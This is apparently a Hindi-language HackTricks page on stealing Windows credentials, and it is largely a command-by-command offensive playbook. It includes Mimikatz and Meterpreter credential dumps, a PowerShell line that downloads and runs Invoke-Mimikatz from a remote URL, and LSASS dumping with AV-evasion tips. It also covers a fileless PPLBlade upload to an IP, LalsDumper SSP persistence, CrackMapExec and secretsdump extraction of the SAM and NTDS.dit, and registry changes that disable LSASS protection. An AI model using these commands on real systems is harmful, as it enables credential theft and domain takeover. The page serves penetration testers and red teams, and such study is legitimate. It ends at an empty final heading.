# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>विंडोज़ क्रेडेंशियल चुराना

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatz के क्रेडेंशियल

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**जानें कि Mimikatz और क्या-क्या कर सकता है** [**इस पेज पर**](credentials-mimikatz.md)।

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**क्रेडेंशियल सुरक्षा के कुछ संभावित तरीकों के बारे में यहाँ जानें।**](credentials-protections.md) **ये सुरक्षा उपाय Mimikatz को कुछ क्रेडेंशियल निकालने से रोक सकते हैं।**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Meterpreter के साथ क्रेडेंशियल

पीड़ित सिस्टम में **पासवर्ड और हैश खोजने** के लिए मेरे बनाए [**Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **का** इस्तेमाल करें।

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>AV से बच निकलना

### Procdump + Mimikatz

चूँकि [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)का **Procdump** **एक वैध Microsoft टूल है**, Defender इसका पता नहीं लगाता।\
आप इस टूल का इस्तेमाल **lsass प्रक्रिया का डंप लेने**, **डंप डाउनलोड करने** और डंप से **क्रेडेंशियल को स्थानीय रूप से** **निकालने** के लिए कर सकते हैं।

आप [SharpDump](https://github.com/GhostPack/SharpDump) का भी इस्तेमाल कर सकते हैं।

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

यह प्रक्रिया [SprayKatz](https://github.com/aas-n/spraykatz) से स्वचालित रूप से पूरी होती है: `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**ध्यान दें**: कुछ **AV** को **lsass.exe का डंप लेने के लिए procdump.exe का इस्तेमाल** **दुर्भावनापूर्ण** लग सकता है और वे इसे **पहचान** सकते हैं, ऐसा इसलिए है क्योंकि वे स्ट्रिंग **"procdump.exe" और "lsass.exe"** को **पहचान** रहे हैं। इसलिए, lsass.exe के **PID** को **आर्ग्युमेंट** के रूप में **देना** **ज़्यादा गुप्त** रहता है प्रोकडंप को, **इसके बजाय** **lsass.exe नाम** देने के।

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>**comsvcs.dll** से lsass का डंप लेना

`C:\Windows\System32` में मौजूद **comsvcs.dll** नाम की DLL क्रैश होने की स्थिति में **प्रक्रिया की मेमोरी का डंप लेने** के लिए ज़िम्मेदार है। इस DLL में **फ़ंक्शन** **`MiniDumpW`** नाम का शामिल है, जिसे `rundll32.exe` का उपयोग करके चलाने के लिए डिज़ाइन किया गया है।\
पहले दो आर्ग्युमेंट इस्तेमाल करना अप्रासंगिक है, लेकिन तीसरा आर्ग्युमेंट तीन घटकों में बँटा होता है। जिस प्रक्रिया का डंप लेना है, उसकी ID पहला घटक होती है; डंप फ़ाइल का स्थान दूसरा घटक होता है; और तीसरा घटक केवल **full** शब्द होता है। कोई वैकल्पिक विकल्प उपलब्ध नहीं हैं।\
इन तीन घटकों को पार्स करने पर DLL डंप फ़ाइल बनाती है और निर्दिष्ट प्रक्रिया की मेमोरी को उस फ़ाइल में स्थानांतरित करती है।\
lsass प्रक्रिया का डंप लेने के लिए **comsvcs.dll** का इस्तेमाल किया जा सकता है, जिससे procdump अपलोड करके चलाने की ज़रूरत नहीं पड़ती। इस विधि का विस्तार से वर्णन यहाँ [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup> किया गया है

निष्पादन के लिए निम्नलिखित कमांड का उपयोग किया जाता है:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**आप इस प्रक्रिया को इसके साथ स्वचालित कर सकते हैं** [**lssasy**](https://github.com/Hackndo/lsassy)।

**ऑर्डिनल-आधारित आह्वान:** `rundll32.exe` `MiniDump` का नाम बताने के बजाय `#+000024` के रूप में वही `comsvcs.dll` एक्सपोर्ट चला सकता है। रिपोर्ट किए गए मामले में, `tasklist` और `find` ने LSASS PID की पहचान की। इससे कमांड लाइन बदलती है, LSASS को डंप करने के लिए आवश्यक पहुँच नहीं। आउटपुट फ़ाइल का एक्सटेंशन `.dmp` होना आवश्यक नहीं है।<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**टास्क मैनेजर से lsass का डंप बनाना**

1. टास्क बार पर राइट-क्लिक करें और टास्क मैनेजर पर क्लिक करें
2. More details पर क्लिक करें
3. Processes टैब में "Local Security Authority Process" प्रक्रिया खोजें
4. "Local Security Authority Process" प्रक्रिया पर राइट-क्लिक करें और "Create dump file" पर क्लिक करें।

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>procdump से lsass का डंप बनाना

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) Microsoft द्वारा हस्ताक्षरित एक बाइनरी है, जो [sysinternals](https://docs.microsoft.com/en-us/sysinternals/) सुइट का हिस्सा है।

पहले से मौजूद पूर्ण-सिस्टम क्रैश डंप, या किसी सुलभ उपयोगकर्ता फ़ोल्डर में उसकी संपीड़ित प्रति, ऑफ़लाइन विश्लेषण के लिए क्रेडेंशियल सामग्री सहेज सकती है। `MEMORY.DMP` और `MEMORY.7z` जैसे फ़ाइलनाम केवल समीक्षा के संकेत हैं: स्रोत और पहुँच की पुष्टि करें, और यह न मानें कि उनमें उपयोगी या वर्तमान क्रेडेंशियल मौजूद हैं।

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>VM स्नैपशॉट से ऑफ़लाइन क्रेडेंशियल निकालना

पढ़ने योग्य VM बैकअप में सहेजी गई **गेस्ट मेमोरी इमेज** हो सकती है, भले ही रन हो रहे गेस्ट या LSASS तक पहुँच न हो। VMware के लिए, `.vmsn` स्नैपशॉट मेटाडेटा और उपलब्ध होने पर उससे संबंधित `.vmem` की पहचान करें; इनमें से किसी को भी `.vmdk` डिस्क इमेज न समझें। `VMkatz` स्नैपशॉट या VM-डायरेक्टरी इनपुट को पार्स करता है और गेस्ट मेमोरी से हैश और टिकट जैसे [Windows लॉगऑन-सत्र क्रेडेंशियल](credentials-mimikatz.md) पुनर्प्राप्त कर सकता है। यह SAM/LSA सामग्री के लिए वर्चुअल डिस्क का निरीक्षण भी कर सकता है। बैकअप फ़ाइलों तक पहुँच होना पूर्वशर्त है, लाइव VM पर डिबग अधिकार नहीं।<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Checkpoint के उदाहरण में एक स्टैंडअलोन VM स्नैपशॉट से **स्थानीय** Administrator NT हैश पुनर्प्राप्त किया गया। यह डोमेन से तभी प्रमाणित हुआ जब पासवर्ड के अलग से दोबारा उपयोग की पुष्टि हुई; बैकअप से मिला स्थानीय हैश अपने आप में डोमेन क्रेडेंशियल नहीं होता। कम मेमोरी वाले होस्ट पर VMkatz पेजों को क्रमिक रूप से स्कैन और रिलीज़ कर सकता है, लेकिन स्नैपशॉट को बड़े विश्लेषण होस्ट पर कॉपी करना फिर भी बेहतर हो सकता है।<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>PPLBlade से lsass का डंप बनाना

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) एक Protected Process Dumper टूल है, जो मेमोरी डंप को अस्पष्ट बनाने और उसे डिस्क पर सहेजे बिना दूरस्थ वर्कस्टेशन पर स्थानांतरित करने का समर्थन करता है।

**मुख्य कार्यक्षमताएँ**:

1. PPL सुरक्षा को बायपास करना
2. Defender की सिग्नेचर-आधारित पहचान प्रणालियों से बचने के लिए मेमोरी डंप फ़ाइलों को अस्पष्ट बनाना
3. RAW और SMB अपलोड विधियों से मेमोरी डंप को डिस्क पर डाले बिना अपलोड करना (फ़ाइललेस डंप)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – MiniDumpWriteDump के बिना SSP-आधारित LSASS डंपिंग

Ink Dragon तीन-चरण वाला डंपर भेजता है, जिसका नाम **LalsDumper** है। यह कभी `MiniDumpWriteDump` को कॉल नहीं करता, इसलिए उस API पर EDR हुक सक्रिय नहीं होते:<sup>[[3]](#references)</sup>

1. **चरण 1 लोडर (`lals.exe`)** – `fdp.dll` में 32 छोटे अंग्रेज़ी अक्षर `d` वाले प्लेसहोल्डर को खोजता है, उसे `rtu.txt` के पूर्ण पथ से बदलता है, पैच की गई DLL को `nfdp.dll` के रूप में सहेजता है, और `AddSecurityPackageA("nfdp","fdp")` को कॉल करता है। इससे **LSASS** दुर्भावनापूर्ण DLL को नए Security Support Provider (SSP) के रूप में लोड करने के लिए बाध्य होता है।
2. **LSASS के अंदर चरण 2** – जब LSASS `nfdp.dll` लोड करता है, तो DLL `rtu.txt` को पढ़ती है, प्रत्येक बाइट को `0x20` से XOR करती है, और निष्पादन आगे सौंपने से पहले डिकोड किए गए ब्लॉब को मेमोरी में मैप करती है।
3. **चरण 3 डंपर** – मैप किया गया पेलोड हैश किए गए API नामों से हल किए गए **डायरेक्ट सिस्टम कॉल** का उपयोग करके MiniDump लॉजिक को फिर से लागू करता है (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`)। `Tom` नाम का एक समर्पित एक्सपोर्ट `%TEMP%\<pid>.ddt` खोलता है, संपीड़ित LSASS डंप को फ़ाइल में स्ट्रीम करता है, और हैंडल बंद कर देता है, ताकि बाद में डेटा बाहर भेजा जा सके।

ऑपरेटर के लिए नोट्स:

* `lals.exe`, `fdp.dll`, `nfdp.dll`, और `rtu.txt` को एक ही डायरेक्टरी में रखें। चरण 1 हार्ड-कोड किए गए प्लेसहोल्डर को `rtu.txt` के पूर्ण पथ से बदलता है, इसलिए इन्हें अलग-अलग रखने से पूरी प्रक्रिया टूट जाती है।
* पंजीकरण `nfdp` को `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages` में जोड़कर किया जाता है। हर बूट पर LSASS से SSP को फिर से लोड करवाने के लिए आप स्वयं यह मान दर्ज कर सकते हैं।
* `%TEMP%\*.ddt` फ़ाइलें संपीड़ित डंप होती हैं। इन्हें स्थानीय रूप से डिकंप्रेस करें, फिर क्रेडेंशियल निकालने के लिए Mimikatz/Volatility को दें।
* `lals.exe` चलाने के लिए एडमिन/SeTcb अधिकार आवश्यक हैं, ताकि `AddSecurityPackageA` सफल हो सके; कॉल लौटने के बाद, LSASS पारदर्शी ढंग से नकली SSP को लोड करता है और चरण 2 निष्पादित करता है।
* डिस्क से DLL हटाने पर भी वह LSASS से नहीं हटती। या तो रजिस्ट्री एंट्री हटाएँ और LSASS को रीस्टार्ट करें (रीबूट), या फिर इसे दीर्घकालिक स्थायित्व के लिए रहने दें।

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>SAM हैश डंप करें

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>LSA सीक्रेट डंप करें

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>टारगेट DC से NTDS.dit डंप करें

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>टारगेट DC से NTDS.dit का पासवर्ड इतिहास डंप करें

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>हर NTDS.dit खाते के लिए pwdLastSet एट्रिब्यूट दिखाएँ

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAM और SYSTEM चुराना

ये फ़ाइलें _C:\windows\system32\config\SAM_ और _C:\windows\system32\config\SYSTEM._ में **स्थित** होनी चाहिए। लेकिन **आप इन्हें सामान्य तरीके से बस कॉपी नहीं कर सकते** , क्योंकि ये सुरक्षित हैं।

### <span class="translation-source-anchor" id="from-registry"></span>रजिस्ट्री से

इन फ़ाइलों को चुराने का सबसे आसान तरीका रजिस्ट्री से उनकी एक कॉपी प्राप्त करना है:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

उन फ़ाइलों को अपनी Kali मशीन पर **डाउनलोड** करें और इनके **हैश निकालें** :

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>वॉल्यूम शैडो कॉपी

इस सेवा का उपयोग करके आप सुरक्षित फ़ाइलों की प्रतिलिपि बना सकते हैं। इसके लिए आपको Administrator होना आवश्यक है।

पहले से उपलब्ध स्नैपशॉट को पढ़ने योग्य नेटवर्क शेयर पर इस्तेमाल करने के अलग तरीके के लिए, [SMB Previous Versions](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share) देखें।

#### <span class="translation-source-anchor" id="using-vssadmin"></span>vssadmin का उपयोग

vssadmin बाइनरी केवल Windows Server संस्करणों में उपलब्ध है

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

लेकिन आप **Powershell** से भी यही कर सकते हैं। यह **SAM फ़ाइल की प्रतिलिपि बनाने** का एक उदाहरण है (इस्तेमाल की गई हार्ड ड्राइव "C:" है और इसे C:\users\Public में सहेजा गया है), लेकिन आप इसका उपयोग किसी भी सुरक्षित फ़ाइल की प्रतिलिपि बनाने के लिए कर सकते हैं:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

पुस्तक का कोड: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

अंत में, आप SAM, SYSTEM और ntds.dit की प्रतिलिपि बनाने के लिए [**PS स्क्रिप्ट Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) का भी उपयोग कर सकते हैं।

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directory क्रेडेंशियल—NTDS.dit**

**NTDS.dit** फ़ाइल को **Active Directory** का हृदय माना जाता है; इसमें उपयोगकर्ता ऑब्जेक्ट, समूह और उनकी सदस्यताओं के बारे में महत्वपूर्ण डेटा होता है। डोमेन उपयोगकर्ताओं के **पासवर्ड हैश** इसी में संग्रहीत होते हैं। यह फ़ाइल **Extensible Storage Engine (ESE)** डेटाबेस है और **_%SystemRoom%/NTDS/ntds.dit_** पर मौजूद होती है।

इस डेटाबेस में तीन मुख्य तालिकाएँ होती हैं:

- **Data Table**: इस तालिका में उपयोगकर्ताओं और समूहों जैसे ऑब्जेक्ट का विवरण संग्रहीत किया जाता है।
- **Link Table**: इसमें समूह सदस्यताओं जैसे संबंधों का हिसाब रखा जाता है।
- **SD Table**: प्रत्येक ऑब्जेक्ट के **सुरक्षा डिस्क्रिप्टर** यहाँ रखे जाते हैं, जो संग्रहीत ऑब्जेक्ट की सुरक्षा और पहुँच नियंत्रण सुनिश्चित करते हैं।

Christoffer Andersson का डेटाबेस-स्तरीय शोध इन तालिकाओं और उनके संस्करण-विशिष्ट व्यवहार का अधिक विस्तार से दस्तावेज़ीकरण करता है।<sup>[[8]](#references)</sup>

Windows इस फ़ाइल के साथ इंटरैक्ट करने के लिए _Ntdsa.dll_ का उपयोग करता है और इसका उपयोग _lsass.exe_ द्वारा किया जाता है। तब, **NTDS.dit** फ़ाइल का **कुछ हिस्सा** **`lsass` के अंदर** मेमोरी में स्थित हो सकता है (प्रदर्शन बेहतर करने के लिए **कैश** का उपयोग किए जाने के कारण, आपको संभवतः हाल ही में एक्सेस किया गया डेटा मिल सकता है)।

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>NTDS.dit के अंदर के हैश डिक्रिप्ट करना

हैश को तीन बार एन्क्रिप्ट किया जाता है:

1. **BOOTKEY** और **RC4** का उपयोग करके पासवर्ड एन्क्रिप्शन कुंजी (**PEK**) को डिक्रिप्ट करें।
2. **हैश** को **PEK** और **RC4** का उपयोग करके डिक्रिप्ट करें।
3. **हैश** को **DES** का उपयोग करके डिक्रिप्ट करें।

**PEK** का **हर डोमेन कंट्रोलर पर समान मान** होता है, लेकिन इसे उस डोमेन कंट्रोलर के विशिष्ट **NTDS.dit** के अंदर **एन्क्रिप्ट** किया जाता है उस डोमेन कंट्रोलर के **SYSTEM** हाइव से **BOOTKEY** . इसलिए, क्रेडेंशियल निकालने के लिए **NTDS.dit** और **SYSTEM** (`C:\Windows\System32\config\SYSTEM`) दोनों की आवश्यकता होती है।

एक अलग [कर्नेल हैंडल-टेबल रीडायरेक्शन तकनीक](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) VSS के बिना पहले से खुली NTDS फ़ाइल ऑब्जेक्ट की प्रतिलिपि बना सकती है, लेकिन इसके लिए डोमेन कंट्रोलर पर मनमाने कर्नेल रीड/राइट प्रिमिटिव की आवश्यकता होती है।<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Ntdsutil का उपयोग करके NTDS.dit की प्रतिलिपि बनाना

Windows Server 2008 से उपलब्ध।

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

आप [**वॉल्यूम शैडो कॉपी**](#stealing-sam-and-system) ट्रिक का उपयोग करके भी **ntds.dit** फ़ाइल की प्रतिलिपि बना सकते हैं। याद रखें कि आपको **SYSTEM फ़ाइल** की भी एक प्रति चाहिए होगी (फिर से, [**इसे रजिस्ट्री से डंप करें या वॉल्यूम शैडो कॉपी**](#stealing-sam-and-system) ट्रिक का उपयोग करें)।

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**NTDS.dit से हैश निकालना**

फ़ाइलें **NTDS.dit** और **SYSTEM** **प्राप्त** करने के बाद, आप हैश **निकालने** के लिए _secretsdump.py_ जैसे टूल का उपयोग कर सकते हैं:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

आप मान्य डोमेन एडमिन उपयोगकर्ता का उपयोग करके उन्हें **स्वचालित रूप से भी निकाल** सकते हैं:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

**बड़ी NTDS.dit फ़ाइलों** के लिए, उन्हें [gosecretsdump](https://github.com/c-sto/gosecretsdump) का उपयोग करके निकालने की सलाह दी जाती है।

अंत में, आप **metasploit मॉड्यूल** _post/windows/gather/credentials/domain_hashdump_ या **mimikatz** `lsadump::lsa /inject` का भी उपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**NTDS.dit से डोमेन ऑब्जेक्ट निकालकर SQLite डेटाबेस में रखना**

NTDS ऑब्जेक्ट को [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite) की मदद से SQLite डेटाबेस में निकाला जा सकता है। केवल सीक्रेट ही नहीं, बल्कि पूरे ऑब्जेक्ट और उनकी विशेषताएँ भी निकाली जाती हैं, ताकि कच्ची NTDS.dit फ़ाइल प्राप्त हो जाने के बाद उनसे और जानकारी निकाली जा सके।

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

`SYSTEM` हाइव वैकल्पिक है, लेकिन सीक्रेट डिक्रिप्ट करने की सुविधा देता है (NT और LM हैश, सप्लीमेंटल क्रेडेंशियल जैसे कि स्पष्ट-पाठ पासवर्ड, Kerberos या ट्रस्ट की, NT और LM पासवर्ड इतिहास)। अन्य जानकारी के साथ, निम्नलिखित डेटा निकाला जाता है: उपयोगकर्ता और मशीन खाते तथा उनके हैश, UAC फ़्लैग, अंतिम लॉगऑन और पासवर्ड परिवर्तन के टाइमस्टैम्प, खातों के विवरण, नाम, UPN, SPN, समूह और उनकी पुनरावर्ती सदस्यताएँ, संगठनात्मक इकाइयों का ट्री और सदस्यताएँ, ट्रस्ट प्रकार, दिशा और विशेषताओं सहित विश्वसनीय डोमेन...

## Lazagne

बाइनरी [यहाँ](https://github.com/AlessandroZ/LaZagne/releases) से डाउनलोड करें। आप इस बाइनरी का उपयोग कई सॉफ़्टवेयर से क्रेडेंशियल निकालने के लिए कर सकते हैं।

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>SAM और LSASS से क्रेडेंशियल निकालने के अन्य टूल

### Windows Credentials Editor (WCE)

इस टूल का उपयोग मेमोरी से क्रेडेंशियल निकालने के लिए किया जा सकता है। इसे यहाँ से डाउनलोड करें: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

SAM फ़ाइल से क्रेडेंशियल निकालें

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

SAM फ़ाइल से क्रेडेंशियल निकालें

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

इसे यहाँ से डाउनलोड करें:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) और बस **चलाएँ** , पासवर्ड निकाल लिए जाएँगे।

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>निष्क्रिय RDP सत्रों का पता लगाना और सुरक्षा नियंत्रणों को कमज़ोर करना

Ink Dragon के FinalDraft RAT में `DumpRDPHistory` नाम का एक टास्कर शामिल है, जिसकी तकनीकें किसी भी रेड टीमर के काम आ सकती हैं:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>DumpRDPHistory-शैली का टेलीमेट्री संग्रह

* **आउटबाउंड RDP लक्ष्य** – `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*` पर मौजूद हर उपयोगकर्ता हाइव को पार्स करें। प्रत्येक सबकी में सर्वर का नाम, `UsernameHint`, और पिछली बार लिखे जाने का टाइमस्टैम्प होता है। आप PowerShell से FinalDraft के लॉजिक को दोहरा सकते हैं:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **इनबाउंड RDP साक्ष्य** – यह पता लगाने के लिए कि किसने मशीन का व्यवस्थापन किया, `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` लॉग में Event ID **21** (सफल लॉगऑन) और **25** (डिस्कनेक्ट) खोजें:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

यह जान लेने के बाद कि कौन-सा Domain Admin नियमित रूप से कनेक्ट करता है, उसके **डिस्कनेक्ट किए गए** सत्र के मौजूद रहते हुए LSASS डंप करें (LalsDumper/Mimikatz से)। CredSSP + NTLM फ़ॉलबैक से उसका वेरिफ़ायर और टोकन LSASS में रह जाते हैं, जिन्हें SMB/WinRM पर फिर से चलाकर `NTDS.dit` प्राप्त किया जा सकता है या डोमेन कंट्रोलर पर पर्सिस्टेंस स्थापित की जा सकती है।

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>FinalDraft द्वारा लक्षित रजिस्ट्री डाउनग्रेड

क्रेडेंशियल चोरी को आसान बनाने के लिए यही इम्प्लांट कई रजिस्ट्री कुंजियों में भी बदलाव करता है:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` इनबाउंड RDP के लिए Restricted Admin को निष्क्रिय करता है; यह उस मोड के ज़रिए पास-द-हैश को **सक्षम नहीं** करता। मान को `0` पर सेट करने से गंतव्य पर Restricted Admin की अनुमति मिलती है, लेकिन क्लाइंट को `/RestrictedAdmin` का अनुरोध करना होगा या ऐसी नीति का उपयोग करना होगा जिसके लिए Restricted Admin आवश्यक हो।<sup>[[14]](#references)</sup> केवल हैश से दूरस्थ व्यवस्थापक अधिकार नहीं मिलते; [RDP प्रमाणीकरण की पूर्वापेक्षाएँ](../../network-services-pentesting/pentesting-rdp.md) देखें।<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` UAC टोकन फ़िल्टरिंग को निष्क्रिय करता है, जिससे स्थानीय व्यवस्थापकों को नेटवर्क पर अप्रतिबंधित टोकन मिलते हैं।
* `DSRMAdminLogonBehavior=2` DSRM व्यवस्थापक को DC ऑनलाइन होने पर लॉगऑन करने देता है, जिससे हमलावरों को एक और अंतर्निहित उच्च-विशेषाधिकार वाला खाता मिल जाता है।
* `RunAsPPL=0` LSASS PPL सुरक्षा हटाता है, जिससे LalsDumper जैसे डंपिंग टूल के लिए मेमोरी तक पहुँचना बेहद आसान हो जाता है।

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServer कॉन्फ़िगरेशन क्रेडेंशियल (सिस्टम पर कब्ज़े के बाद)

